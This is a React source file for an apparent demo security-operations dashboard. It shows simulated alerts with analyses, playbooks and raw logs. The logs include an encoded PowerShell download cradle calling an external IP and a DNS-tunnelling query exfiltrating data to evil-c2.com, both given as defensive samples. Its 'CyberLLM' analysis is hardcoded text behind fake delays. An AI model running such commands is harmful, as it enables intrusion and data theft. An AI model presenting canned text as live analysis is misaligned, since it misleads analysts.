import { useState, useEffect, useRef } from "react";

// ─── Simulated Alert Data ───────────────────────────────────────────────────
const ALERT_TEMPLATES = [
  {
    id: "ALT-2024-0847",
    title: "PowerShell Encoded Command Execution",
    source: "EDR - CrowdStrike",
    severity: "critical",
    score: 92,
    timestamp: "2024-03-15T14:32:18Z",
    src_ip: "10.0.12.45",
    dst_ip: "185.220.101.34",
    hostname: "WRK-FIN-042",
    user: "j.martinez",
    mitre: ["T1059.001", "T1027"],
    mitre_tactics: ["Execution", "Defense Evasion"],
    raw_log: 'Process: powershell.exe | Args: -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALgAyADIAMAA) | PID: 4892 | PPID: 3104 (explorer.exe)',
    analysis: "A PowerShell process was launched with a Base64-encoded command, which is a common technique used by attackers to obfuscate malicious payloads. The encoded command decodes to a download cradle that fetches and executes a remote script from an external IP address. This is consistent with initial access or post-exploitation activity. The parent process (explorer.exe) suggests user-initiated execution, possibly via a phishing attachment. Recommended actions: isolate the host immediately, capture memory dump, block the external IP at the firewall, and investigate the user's recent email activity for phishing indicators.",
    playbook: ["Isolate host WRK-FIN-042 from network", "Capture memory dump using WinPmem", "Block IP 185.220.101.34 at perimeter firewall", "Check email gateway for messages to j.martinez in last 24h", "Search EDR for other hosts connecting to 185.220.101.34", "Preserve PowerShell script block logs (Event ID 4104)", "Escalate to Tier 2 for malware analysis"],
  },
  {
    id: "ALT-2024-0848",
    title: "Kerberoasting - Suspicious TGS Request",
    source: "SIEM - Splunk",
    severity: "high",
    score: 78,
    timestamp: "2024-03-15T14:28:05Z",
    src_ip: "10.0.8.22",
    dst_ip: "10.0.1.5",
    hostname: "WRK-DEV-019",
    user: "svc_backup",
    mitre: ["T1558.003"],
    mitre_tactics: ["Credential Access"],
    raw_log: "EventID: 4769 | ServiceName: MSSQLSvc/DB-PROD-01 | TicketEncryption: 0x17 (RC4) | Client: svc_backup@CORP.LOCAL | TicketOptions: 0x40810000",
    analysis: "Multiple Kerberos TGS requests were detected using RC4 encryption (downgrade from AES), targeting service accounts with Service Principal Names. This pattern is consistent with Kerberoasting, where an attacker requests service tickets that can be cracked offline to recover service account passwords. The requesting account (svc_backup) may be compromised. RC4 encryption is weaker and preferred by attackers for offline cracking. Investigate whether svc_backup credentials were recently exposed or if the account shows other suspicious activity.",
    playbook: ["Verify svc_backup account activity - check logon history", "Reset password for targeted service account (MSSQLSvc)", "Audit all accounts with SPNs for weak passwords", "Enable AES-only Kerberos encryption via Group Policy", "Check for BloodHound or SharpRoast artifacts on WRK-DEV-019", "Monitor for additional TGS requests with RC4 encryption"],
  },
  {
    id: "ALT-2024-0849",
    title: "Lateral Movement via PsExec",
    source: "EDR - SentinelOne",
    severity: "critical",
    score: 88,
    timestamp: "2024-03-15T14:35:42Z",
    src_ip: "10.0.12.45",
    dst_ip: "10.0.5.100",
    hostname: "SRV-DC-01",
    user: "admin_jsmith",
    mitre: ["T1570", "T1021.002"],
    mitre_tactics: ["Lateral Movement"],
    raw_log: "Service installed: PSEXESVC | Path: %SystemRoot%\\PSEXESVC.exe | Source: 10.0.12.45 | Account: CORP\\admin_jsmith | Target: SRV-DC-01",
    analysis: "PsExec service installation was detected on the domain controller, originating from the same workstation (WRK-FIN-042) involved in the earlier PowerShell alert. This indicates lateral movement following initial compromise. The attacker is using compromised admin credentials to move to high-value targets. The domain controller being targeted suggests the attacker may be attempting to gain domain-level persistence or extract credentials. This is a high-priority incident requiring immediate containment.",
    playbook: ["CRITICAL: Isolate SRV-DC-01 - coordinate with IT management first", "Block lateral movement from 10.0.12.45 to all servers", "Reset admin_jsmith credentials immediately", "Check for DCSync or NTDS.dit extraction attempts", "Review Security Event Log 7045 (service installation) on DC", "Activate full incident response - escalate to IR lead", "Begin forensic imaging of both WRK-FIN-042 and SRV-DC-01"],
  },
  {
    id: "ALT-2024-0850",
    title: "DNS Tunneling - Anomalous Query Pattern",
    source: "NDR - Zeek",
    severity: "medium",
    score: 65,
    timestamp: "2024-03-15T14:22:11Z",
    src_ip: "10.0.9.88",
    dst_ip: "8.8.8.8",
    hostname: "WRK-MKT-007",
    user: "a.chen",
    mitre: ["T1071.004", "T1048.003"],
    mitre_tactics: ["Command and Control", "Exfiltration"],
    raw_log: "DNS Query: aG9zdG5hbWU9V1JLLU1LVC0wMDcmZGF0YT1jb25maWRlbnRpYWw=.data.evil-c2.com | Type: TXT | Response: 185.143.223.77 | Query Length: 87 chars | Frequency: 142 queries/min",
    analysis: "The host is generating an unusually high volume of DNS queries with long, Base64-encoded subdomain labels to an external domain. This pattern is characteristic of DNS tunneling, a technique used to exfiltrate data or establish command-and-control channels by encoding data within DNS queries. The query frequency (142/min) and encoded subdomain structure strongly suggest automated tool usage rather than normal browsing. The destination domain should be investigated for known C2 infrastructure.",
    playbook: ["Block domain evil-c2.com at DNS resolver and firewall", "Isolate WRK-MKT-007 from network", "Decode Base64 subdomains to determine data being exfiltrated", "Check proxy logs for a.chen's browsing activity", "Search for DNS tunneling tools (dnscat2, iodine) on the host", "Review data classification of files accessed by a.chen"],
  },
  {
    id: "ALT-2024-0851",
    title: "Brute Force - Multiple Failed Logins",
    source: "SIEM - Splunk",
    severity: "low",
    score: 35,
    timestamp: "2024-03-15T14:18:33Z",
    src_ip: "203.0.113.42",
    dst_ip: "10.0.1.10",
    hostname: "VPN-GW-01",
    user: "multiple",
    mitre: ["T1110.001"],
    mitre_tactics: ["Credential Access"],
    raw_log: "EventID: 4625 | LogonType: 10 | TargetUsers: admin, administrator, root, vpnuser, jsmith | SourceIP: 203.0.113.42 | FailureCount: 847 in 300s",
    analysis: "An external IP address is conducting a credential brute force attack against the VPN gateway, attempting common usernames at a high rate. While this is a common automated attack and the accounts appear to have withstood the attempts so far, the volume suggests a targeted campaign rather than opportunistic scanning. Check if any of the targeted usernames are valid accounts and verify account lockout policies are enforced.",
    playbook: ["Block source IP 203.0.113.42 at perimeter firewall", "Verify account lockout policy is active (threshold: 5 attempts)", "Check if any targeted usernames match valid accounts", "Add IP to threat intelligence watchlist", "Review VPN gateway logs for any successful authentications from this IP", "Consider implementing geographic-based access controls"],
  },
];

const SEVERITY_CONFIG = {
  critical: { color: "#ff2b2b", bg: "#2a0808", border: "#4a1010", label: "CRITICAL", icon: "⬤" },
  high: { color: "#ff8c00", bg: "#2a1a00", border: "#4a2a00", label: "HIGH", icon: "⬤" },
  medium: { color: "#ffd000", bg: "#2a2400", border: "#4a3a00", label: "MEDIUM", icon: "⬤" },
  low: { color: "#00cc88", bg: "#002a1a", border: "#004a2a", label: "LOW", icon: "⬤" },
};

const MITRE_TECHNIQUES = {
  "T1059.001": { name: "PowerShell", tactic: "Execution" },
  "T1027": { name: "Obfuscated Files or Info", tactic: "Defense Evasion" },
  "T1558.003": { name: "Kerberoasting", tactic: "Credential Access" },
  "T1570": { name: "Lateral Tool Transfer", tactic: "Lateral Movement" },
  "T1021.002": { name: "SMB/Windows Admin Shares", tactic: "Lateral Movement" },
  "T1071.004": { name: "DNS", tactic: "Command and Control" },
  "T1048.003": { name: "Exfil Over Unencrypted Protocol", tactic: "Exfiltration" },
  "T1110.001": { name: "Password Guessing", tactic: "Credential Access" },
};

// ─── Main Component ─────────────────────────────────────────────────────────
export default function SOCAssistant() {
  const [alerts, setAlerts] = useState(ALERT_TEMPLATES);
  const [selectedAlert, setSelectedAlert] = useState(null);
  const [activePanel, setActivePanel] = useState("analysis");
  const [isAnalyzing, setIsAnalyzing] = useState(false);
  const [chatInput, setChatInput] = useState("");
  const [chatMessages, setChatMessages] = useState([]);
  const [isChatting, setIsChatting] = useState(false);
  const [filterSeverity, setFilterSeverity] = useState("all");
  const [currentTime, setCurrentTime] = useState(new Date());
  const chatEndRef = useRef(null);

  useEffect(() => {
    const timer = setInterval(() => setCurrentTime(new Date()), 1000);
    return () => clearInterval(timer);
  }, []);

  useEffect(() => {
    chatEndRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [chatMessages]);

  const filteredAlerts = filterSeverity === "all"
    ? alerts
    : alerts.filter(a => a.severity === filterSeverity);

  const stats = {
    total: alerts.length,
    critical: alerts.filter(a => a.severity === "critical").length,
    high: alerts.filter(a => a.severity === "high").length,
    medium: alerts.filter(a => a.severity === "medium").length,
    low: alerts.filter(a => a.severity === "low").length,
    avgScore: Math.round(alerts.reduce((s, a) => s + a.score, 0) / alerts.length),
  };

  const handleSelectAlert = (alert) => {
    setSelectedAlert(alert);
    setIsAnalyzing(true);
    setChatMessages([]);
    setTimeout(() => setIsAnalyzing(false), 1200 + Math.random() * 800);
  };

  const CHAT_RESPONSES = {
    "block": "To block the source IP, add a deny rule at the perimeter firewall: iptables -A INPUT -s {ip} -j DROP. Also add the IP to your threat intelligence platform blocklist and update your SIEM correlation rules to alert on any future connections from this address.",
    "isolate": "To isolate the affected host: 1) Disable the network interface via EDR console, 2) If EDR is unavailable, use switch port shutdown, 3) Do NOT power off the machine — preserve volatile memory for forensics, 4) Begin memory acquisition with WinPmem before any other action.",
    "investigate": "Investigation steps: 1) Collect forensic artifacts — memory dump, disk image, event logs, 2) Review process execution chain from parent to child, 3) Check for persistence mechanisms — scheduled tasks, registry run keys, services, 4) Correlate network connections with threat intelligence feeds, 5) Timeline analysis across all related hosts.",
    "report": "Incident report should include: Executive summary, timeline of events, affected systems and users, root cause analysis, MITRE ATT&CK mapping, evidence collected, containment actions taken, remediation steps, and recommendations for prevention. Use your organization's IR report template.",
    "default": "I can help with threat analysis, incident response procedures, MITRE ATT&CK mapping, and security recommendations. For this alert, I recommend reviewing the detailed analysis panel and following the automated playbook steps. Ask me about specific actions like blocking IPs, isolating hosts, or investigating artifacts.",
  };

  const handleChat = () => {
    if (!chatInput.trim() || isChatting) return;
    const msg = chatInput.trim();
    setChatInput("");
    setChatMessages(prev => [...prev, { role: "user", content: msg }]);
    setIsChatting(true);

    setTimeout(() => {
      const lower = msg.toLowerCase();
      let response = CHAT_RESPONSES.default;
      if (lower.includes("block") || lower.includes("firewall")) {
        response = CHAT_RESPONSES.block.replace("{ip}", selectedAlert?.src_ip || "the source IP");
      } else if (lower.includes("isolat") || lower.includes("contain")) {
        response = CHAT_RESPONSES.isolate;
      } else if (lower.includes("investigat") || lower.includes("forensic") || lower.includes("artifact")) {
        response = CHAT_RESPONSES.investigate;
      } else if (lower.includes("report") || lower.includes("document")) {
        response = CHAT_RESPONSES.report;
      }
      setChatMessages(prev => [...prev, { role: "assistant", content: response }]);
      setIsChatting(false);
    }, 600 + Math.random() * 1000);
  };

  // ─── Styles ─────────────────────────────────────────────────────────────
  const s = {
    root: {
      height: "100vh", display: "flex", flexDirection: "column", background: "#06080c",
      color: "#c8cdd5", fontFamily: "'IBM Plex Sans', -apple-system, sans-serif", overflow: "hidden",
    },
    topbar: {
      height: 48, background: "#0a0d14", borderBottom: "1px solid #1a1f2e",
      display: "flex", alignItems: "center", justifyContent: "space-between", padding: "0 16px",
    },
    logo: { display: "flex", alignItems: "center", gap: 8 },
    logoMark: {
      width: 28, height: 28, borderRadius: 6, display: "flex", alignItems: "center", justifyContent: "center",
      fontSize: 13, fontWeight: 800, color: "#000",
      background: "linear-gradient(135deg, #00e87b, #00b86b)",
    },
    logoText: { fontSize: 15, fontWeight: 700, color: "#00e87b", letterSpacing: -0.3 },
    logoSub: { fontSize: 10, color: "#4a5068", fontFamily: "'IBM Plex Mono', monospace", marginLeft: 8 },
    clock: { fontSize: 12, fontFamily: "'IBM Plex Mono', monospace", color: "#4a5068" },
    main: { flex: 1, display: "flex", overflow: "hidden" },
    sidebar: {
      width: 340, borderRight: "1px solid #1a1f2e", display: "flex", flexDirection: "column",
      background: "#080b10",
    },
    sidebarHeader: {
      padding: "12px 14px", borderBottom: "1px solid #1a1f2e",
      display: "flex", alignItems: "center", justifyContent: "space-between",
    },
    filterBar: {
      display: "flex", gap: 4, padding: "8px 14px", borderBottom: "1px solid #1a1f2e",
    },
    filterBtn: (active) => ({
      padding: "3px 8px", borderRadius: 4, border: "none", fontSize: 10, fontWeight: 600,
      cursor: "pointer", fontFamily: "'IBM Plex Mono', monospace",
      background: active ? "#1a2a1f" : "transparent", color: active ? "#00e87b" : "#4a5068",
    }),
    alertList: { flex: 1, overflowY: "auto" },
    alertItem: (selected, severity) => ({
      padding: "12px 14px", borderBottom: "1px solid #12161f", cursor: "pointer",
      background: selected ? "#0f1520" : "transparent",
      borderLeft: selected ? `3px solid ${SEVERITY_CONFIG[severity].color}` : "3px solid transparent",
      transition: "all 0.15s",
    }),
    content: { flex: 1, display: "flex", flexDirection: "column", overflow: "hidden" },
    statsBar: {
      display: "flex", gap: 1, padding: "0", borderBottom: "1px solid #1a1f2e", background: "#080b10",
    },
    statBox: {
      flex: 1, padding: "10px 14px", borderRight: "1px solid #1a1f2e",
      display: "flex", flexDirection: "column", alignItems: "center",
    },
    statVal: (color) => ({
      fontSize: 22, fontWeight: 700, color: color, fontFamily: "'IBM Plex Mono', monospace",
    }),
    statLabel: { fontSize: 9, color: "#4a5068", textTransform: "uppercase", letterSpacing: 0.5, marginTop: 2 },
    tabBar: {
      display: "flex", borderBottom: "1px solid #1a1f2e", background: "#080b10",
    },
    tab: (active) => ({
      padding: "8px 16px", fontSize: 12, fontWeight: 600, cursor: "pointer", border: "none",
      background: "transparent", color: active ? "#00e87b" : "#4a5068",
      borderBottom: active ? "2px solid #00e87b" : "2px solid transparent",
      fontFamily: "'IBM Plex Sans', sans-serif",
    }),
    panelArea: { flex: 1, overflowY: "auto", padding: 16 },
    card: {
      background: "#0c1018", border: "1px solid #1a1f2e", borderRadius: 8, padding: 16, marginBottom: 12,
    },
    cardTitle: {
      fontSize: 11, fontWeight: 700, textTransform: "uppercase", letterSpacing: 0.8,
      color: "#4a5068", marginBottom: 10,
    },
    badge: (color, bg) => ({
      display: "inline-flex", alignItems: "center", gap: 4, padding: "2px 8px",
      borderRadius: 4, fontSize: 10, fontWeight: 700, color: color,
      background: bg, fontFamily: "'IBM Plex Mono', monospace",
    }),
    mitreBadge: {
      display: "inline-flex", padding: "4px 10px", borderRadius: 4, fontSize: 11,
      background: "#10141e", border: "1px solid #1a1f2e", color: "#8890a8", marginRight: 6, marginBottom: 6,
      fontFamily: "'IBM Plex Mono', monospace",
    },
    playStep: (i) => ({
      display: "flex", gap: 10, padding: "8px 0", borderBottom: "1px solid #12161f",
      animation: `fadeSlide 0.3s ease ${i * 0.08}s both`,
    }),
    stepNum: {
      width: 22, height: 22, borderRadius: "50%", background: "#0a2a15", color: "#00e87b",
      display: "flex", alignItems: "center", justifyContent: "center", fontSize: 10, fontWeight: 700,
      flexShrink: 0, marginTop: 1,
    },
    chatBox: {
      borderTop: "1px solid #1a1f2e", padding: 12, background: "#080b10",
      display: "flex", gap: 8,
    },
    chatInput: {
      flex: 1, background: "#0c1018", border: "1px solid #1a1f2e", borderRadius: 6,
      padding: "8px 12px", color: "#c8cdd5", fontSize: 13, outline: "none",
      fontFamily: "'IBM Plex Sans', sans-serif",
    },
    chatSend: {
      padding: "8px 14px", borderRadius: 6, border: "none", background: "#00e87b",
      color: "#000", fontWeight: 700, fontSize: 12, cursor: "pointer", fontFamily: "inherit",
    },
  };

  return (
    <div style={s.root}>
      <style>{`
        @import url('https://fonts.googleapis.com/css2?family=IBM+Plex+Mono:wght@400;500;600;700&family=IBM+Plex+Sans:wght@400;500;600;700&display=swap');
        @keyframes fadeSlide { from { opacity:0; transform:translateX(-8px); } to { opacity:1; transform:translateX(0); } }
        @keyframes pulse2 { 0%,100%{opacity:1} 50%{opacity:0.3} }
        @keyframes scanline { 0%{transform:translateY(-100%)} 100%{transform:translateY(100%)} }
        ::-webkit-scrollbar { width:4px; }
        ::-webkit-scrollbar-track { background:transparent; }
        ::-webkit-scrollbar-thumb { background:#1a1f2e; border-radius:2px; }
        input::placeholder { color:#2a3048; }
      `}</style>

      {/* Top Bar */}
      <div style={s.topbar}>
        <div style={s.logo}>
          <div style={s.logoMark}>C</div>
          <span style={s.logoText}>SOC Assistant</span>
          <span style={s.logoSub}>powered by CyberLLM-350M</span>
        </div>
        <div style={{ display: "flex", alignItems: "center", gap: 16 }}>
          <div style={{ display: "flex", alignItems: "center", gap: 6 }}>
            <div style={{ width: 6, height: 6, borderRadius: "50%", background: "#00e87b", animation: "pulse2 2s infinite" }} />
            <span style={{ fontSize: 11, color: "#4a5068", fontFamily: "'IBM Plex Mono', monospace" }}>MONITORING</span>
          </div>
          <span style={s.clock}>{currentTime.toLocaleTimeString()}</span>
        </div>
      </div>

      <div style={s.main}>
        {/* Alert Sidebar */}
        <div style={s.sidebar}>
          <div style={s.sidebarHeader}>
            <span style={{ fontSize: 12, fontWeight: 700, color: "#8890a8" }}>ALERT FEED</span>
            <span style={{ ...s.badge("#ff2b2b", "#2a0808") }}>{stats.critical} CRIT</span>
          </div>
          <div style={s.filterBar}>
            {["all", "critical", "high", "medium", "low"].map(f => (
              <button key={f} style={s.filterBtn(filterSeverity === f)} onClick={() => setFilterSeverity(f)}>
                {f.toUpperCase()}
              </button>
            ))}
          </div>
          <div style={s.alertList}>
            {filteredAlerts.map(alert => {
              const sev = SEVERITY_CONFIG[alert.severity];
              return (
                <div
                  key={alert.id}
                  style={s.alertItem(selectedAlert?.id === alert.id, alert.severity)}
                  onClick={() => handleSelectAlert(alert)}
                  onMouseEnter={e => { if (selectedAlert?.id !== alert.id) e.currentTarget.style.background = "#0c1018"; }}
                  onMouseLeave={e => { if (selectedAlert?.id !== alert.id) e.currentTarget.style.background = "transparent"; }}
                >
                  <div style={{ display: "flex", justifyContent: "space-between", alignItems: "flex-start", marginBottom: 4 }}>
                    <span style={{ fontSize: 12, fontWeight: 600, color: "#c8cdd5", lineHeight: 1.3, flex: 1 }}>{alert.title}</span>
                    <span style={{ ...s.badge(sev.color, sev.bg), marginLeft: 8, flexShrink: 0 }}>
                      {sev.icon} {sev.label}
                    </span>
                  </div>
                  <div style={{ display: "flex", justifyContent: "space-between", marginTop: 6 }}>
                    <span style={{ fontSize: 10, color: "#3a4058", fontFamily: "'IBM Plex Mono', monospace" }}>{alert.id}</span>
                    <span style={{ fontSize: 10, color: "#3a4058", fontFamily: "'IBM Plex Mono', monospace" }}>{alert.source}</span>
                  </div>
                  <div style={{ display: "flex", gap: 12, marginTop: 4 }}>
                    <span style={{ fontSize: 10, color: "#3a4058" }}>SRC: {alert.src_ip}</span>
                    <span style={{ fontSize: 10, color: "#3a4058" }}>HOST: {alert.hostname}</span>
                  </div>
                </div>
              );
            })}
          </div>
        </div>

        {/* Main Content */}
        <div style={s.content}>
          {/* Stats Bar */}
          <div style={s.statsBar}>
            <div style={s.statBox}>
              <div style={s.statVal("#c8cdd5")}>{stats.total}</div>
              <div style={s.statLabel}>Total Alerts</div>
            </div>
            <div style={s.statBox}>
              <div style={s.statVal("#ff2b2b")}>{stats.critical}</div>
              <div style={s.statLabel}>Critical</div>
            </div>
            <div style={s.statBox}>
              <div style={s.statVal("#ff8c00")}>{stats.high}</div>
              <div style={s.statLabel}>High</div>
            </div>
            <div style={s.statBox}>
              <div style={s.statVal("#ffd000")}>{stats.medium}</div>
              <div style={s.statLabel}>Medium</div>
            </div>
            <div style={s.statBox}>
              <div style={s.statVal("#00cc88")}>{stats.low}</div>
              <div style={s.statLabel}>Low</div>
            </div>
            <div style={s.statBox}>
              <div style={s.statVal("#00e87b")}>{stats.avgScore}</div>
              <div style={s.statLabel}>Avg Score</div>
            </div>
          </div>

          {selectedAlert ? (
            <>
              {/* Alert Header */}
              <div style={{ padding: "12px 16px", borderBottom: "1px solid #1a1f2e", background: "#080b10" }}>
                <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center" }}>
                  <div>
                    <div style={{ fontSize: 15, fontWeight: 700, color: "#e0e4ec" }}>{selectedAlert.title}</div>
                    <div style={{ fontSize: 11, color: "#4a5068", fontFamily: "'IBM Plex Mono', monospace", marginTop: 3 }}>
                      {selectedAlert.id} · {selectedAlert.source} · {selectedAlert.hostname} · {selectedAlert.user}
                    </div>
                  </div>
                  <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
                    <div style={{
                      width: 48, height: 48, borderRadius: "50%",
                      border: `3px solid ${SEVERITY_CONFIG[selectedAlert.severity].color}`,
                      display: "flex", alignItems: "center", justifyContent: "center",
                      fontFamily: "'IBM Plex Mono', monospace", fontSize: 16, fontWeight: 700,
                      color: SEVERITY_CONFIG[selectedAlert.severity].color,
                    }}>
                      {selectedAlert.score}
                    </div>
                  </div>
                </div>
              </div>

              {/* Tabs */}
              <div style={s.tabBar}>
                {[
                  { key: "analysis", label: "AI Analysis" },
                  { key: "playbook", label: "Response Playbook" },
                  { key: "mitre", label: "MITRE ATT&CK" },
                  { key: "raw", label: "Raw Log" },
                  { key: "chat", label: "Ask CyberLLM" },
                ].map(t => (
                  <button key={t.key} style={s.tab(activePanel === t.key)} onClick={() => setActivePanel(t.key)}>
                    {t.label}
                  </button>
                ))}
              </div>

              {/* Panel Content */}
              <div style={s.panelArea}>
                {activePanel === "analysis" && (
                  <div>
                    <div style={s.card}>
                      <div style={s.cardTitle}>CyberLLM Threat Analysis</div>
                      {isAnalyzing ? (
                        <div style={{ display: "flex", alignItems: "center", gap: 8, color: "#4a5068" }}>
                          <div style={{ display: "flex", gap: 3 }}>
                            {[0,1,2].map(i => (
                              <div key={i} style={{ width: 5, height: 5, borderRadius: "50%", background: "#00e87b", animation: `pulse2 1.4s infinite ${i*0.2}s` }} />
                            ))}
                          </div>
                          <span style={{ fontSize: 12, fontFamily: "'IBM Plex Mono', monospace" }}>Analyzing with CyberLLM-350M...</span>
                        </div>
                      ) : (
                        <div style={{ fontSize: 13, lineHeight: 1.8, color: "#a0a8b8" }}>
                          {selectedAlert.analysis}
                        </div>
                      )}
                    </div>
                    <div style={s.card}>
                      <div style={s.cardTitle}>Alert Details</div>
                      <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 8 }}>
                        {[
                          ["Source IP", selectedAlert.src_ip],
                          ["Destination IP", selectedAlert.dst_ip],
                          ["Hostname", selectedAlert.hostname],
                          ["User", selectedAlert.user],
                          ["Risk Score", `${selectedAlert.score}/100`],
                          ["Source", selectedAlert.source],
                        ].map(([label, val]) => (
                          <div key={label} style={{ padding: "8px 10px", background: "#080b10", borderRadius: 4 }}>
                            <div style={{ fontSize: 10, color: "#3a4058", marginBottom: 2 }}>{label}</div>
                            <div style={{ fontSize: 12, color: "#c8cdd5", fontFamily: "'IBM Plex Mono', monospace" }}>{val}</div>
                          </div>
                        ))}
                      </div>
                    </div>
                  </div>
                )}

                {activePanel === "playbook" && (
                  <div style={s.card}>
                    <div style={s.cardTitle}>Automated Response Playbook</div>
                    {selectedAlert.playbook.map((step, i) => (
                      <div key={i} style={s.playStep(i)}>
                        <div style={s.stepNum}>{i + 1}</div>
                        <div style={{ fontSize: 13, color: "#a0a8b8", lineHeight: 1.5 }}>{step}</div>
                      </div>
                    ))}
                    <div style={{ marginTop: 14, display: "flex", gap: 8 }}>
                      <button style={{
                        padding: "8px 16px", borderRadius: 6, border: "1px solid #1a3a1f",
                        background: "#0a2a15", color: "#00e87b", fontSize: 12, fontWeight: 600,
                        cursor: "pointer", fontFamily: "inherit",
                      }}>
                        Execute Playbook
                      </button>
                      <button style={{
                        padding: "8px 16px", borderRadius: 6, border: "1px solid #1a1f2e",
                        background: "transparent", color: "#4a5068", fontSize: 12, fontWeight: 600,
                        cursor: "pointer", fontFamily: "inherit",
                      }}>
                        Export as PDF
                      </button>
                    </div>
                  </div>
                )}

                {activePanel === "mitre" && (
                  <div>
                    <div style={s.card}>
                      <div style={s.cardTitle}>Mapped Techniques</div>
                      {selectedAlert.mitre.map(tid => {
                        const tech = MITRE_TECHNIQUES[tid];
                        return (
                          <div key={tid} style={{
                            padding: "10px 14px", background: "#080b10", borderRadius: 6,
                            border: "1px solid #12161f", marginBottom: 8,
                            display: "flex", justifyContent: "space-between", alignItems: "center",
                          }}>
                            <div>
                              <span style={{ fontSize: 12, fontWeight: 600, color: "#00e87b", fontFamily: "'IBM Plex Mono', monospace" }}>{tid}</span>
                              <span style={{ fontSize: 12, color: "#8890a8", marginLeft: 8 }}>{tech?.name}</span>
                            </div>
                            <span style={s.badge("#ffd000", "#2a2400")}>{tech?.tactic}</span>
                          </div>
                        );
                      })}
                    </div>
                    <div style={s.card}>
                      <div style={s.cardTitle}>ATT&CK Tactics Chain</div>
                      <div style={{ display: "flex", gap: 6, flexWrap: "wrap" }}>
                        {selectedAlert.mitre_tactics.map((tactic, i) => (
                          <div key={tactic} style={{ display: "flex", alignItems: "center", gap: 6 }}>
                            <div style={{
                              padding: "6px 12px", borderRadius: 4, background: "#0a2a15",
                              border: "1px solid #1a3a1f", color: "#00e87b", fontSize: 12, fontWeight: 600,
                            }}>
                              {tactic}
                            </div>
                            {i < selectedAlert.mitre_tactics.length - 1 && (
                              <span style={{ color: "#2a3048", fontSize: 16 }}>→</span>
                            )}
                          </div>
                        ))}
                      </div>
                    </div>
                  </div>
                )}

                {activePanel === "raw" && (
                  <div style={s.card}>
                    <div style={s.cardTitle}>Raw Log Data</div>
                    <pre style={{
                      background: "#040608", border: "1px solid #12161f", borderRadius: 4,
                      padding: 14, fontSize: 11, color: "#00e87b", fontFamily: "'IBM Plex Mono', monospace",
                      lineHeight: 1.6, whiteSpace: "pre-wrap", wordBreak: "break-all", overflowX: "auto",
                    }}>
                      {selectedAlert.raw_log}
                    </pre>
                  </div>
                )}

                {activePanel === "chat" && (
                  <div style={{ display: "flex", flexDirection: "column", height: "100%" }}>
                    <div style={{ flex: 1, overflowY: "auto", marginBottom: 12 }}>
                      {chatMessages.length === 0 && (
                        <div style={{ textAlign: "center", padding: "30px 20px", color: "#3a4058", fontSize: 13 }}>
                          Ask CyberLLM about this alert — investigation steps, containment actions, or forensic procedures.
                        </div>
                      )}
                      {chatMessages.map((msg, i) => (
                        <div key={i} style={{ display: "flex", gap: 8, marginBottom: 12, animation: `fadeSlide 0.3s ease` }}>
                          <div style={{
                            width: 24, height: 24, borderRadius: 5, flexShrink: 0,
                            background: msg.role === "user" ? "#1a1a30" : "#0a2a15",
                            border: `1px solid ${msg.role === "user" ? "#2a2a4a" : "#1a3a1f"}`,
                            display: "flex", alignItems: "center", justifyContent: "center",
                            fontSize: 10, fontWeight: 700, color: msg.role === "user" ? "#6666aa" : "#00e87b",
                          }}>
                            {msg.role === "user" ? "Y" : "C"}
                          </div>
                          <div style={{
                            fontSize: 13, lineHeight: 1.6, color: msg.role === "user" ? "#c8cdd5" : "#a0a8b8",
                            fontFamily: msg.role === "assistant" ? "'IBM Plex Mono', monospace" : "inherit",
                            fontSize: msg.role === "assistant" ? 12 : 13,
                          }}>
                            {msg.content}
                          </div>
                        </div>
                      ))}
                      {isChatting && (
                        <div style={{ display: "flex", gap: 3, padding: 8 }}>
                          {[0,1,2].map(i => (
                            <div key={i} style={{ width: 5, height: 5, borderRadius: "50%", background: "#00e87b", animation: `pulse2 1.4s infinite ${i*0.2}s` }} />
                          ))}
                        </div>
                      )}
                      <div ref={chatEndRef} />
                    </div>
                    <div style={{ display: "flex", gap: 8 }}>
                      <input
                        value={chatInput}
                        onChange={e => setChatInput(e.target.value)}
                        onKeyDown={e => e.key === "Enter" && handleChat()}
                        placeholder="Ask about this alert..."
                        style={s.chatInput}
                      />
                      <button onClick={handleChat} disabled={isChatting} style={s.chatSend}>Send</button>
                    </div>
                  </div>
                )}
              </div>
            </>
          ) : (
            <div style={{ flex: 1, display: "flex", alignItems: "center", justifyContent: "center", flexDirection: "column", gap: 12 }}>
              <div style={{ fontSize: 48, filter: "grayscale(0.5)" }}>🛡️</div>
              <div style={{ fontSize: 18, fontWeight: 700, color: "#2a3048" }}>Select an alert to analyze</div>
              <div style={{ fontSize: 13, color: "#1a1f2e" }}>CyberLLM will provide AI-powered threat analysis</div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
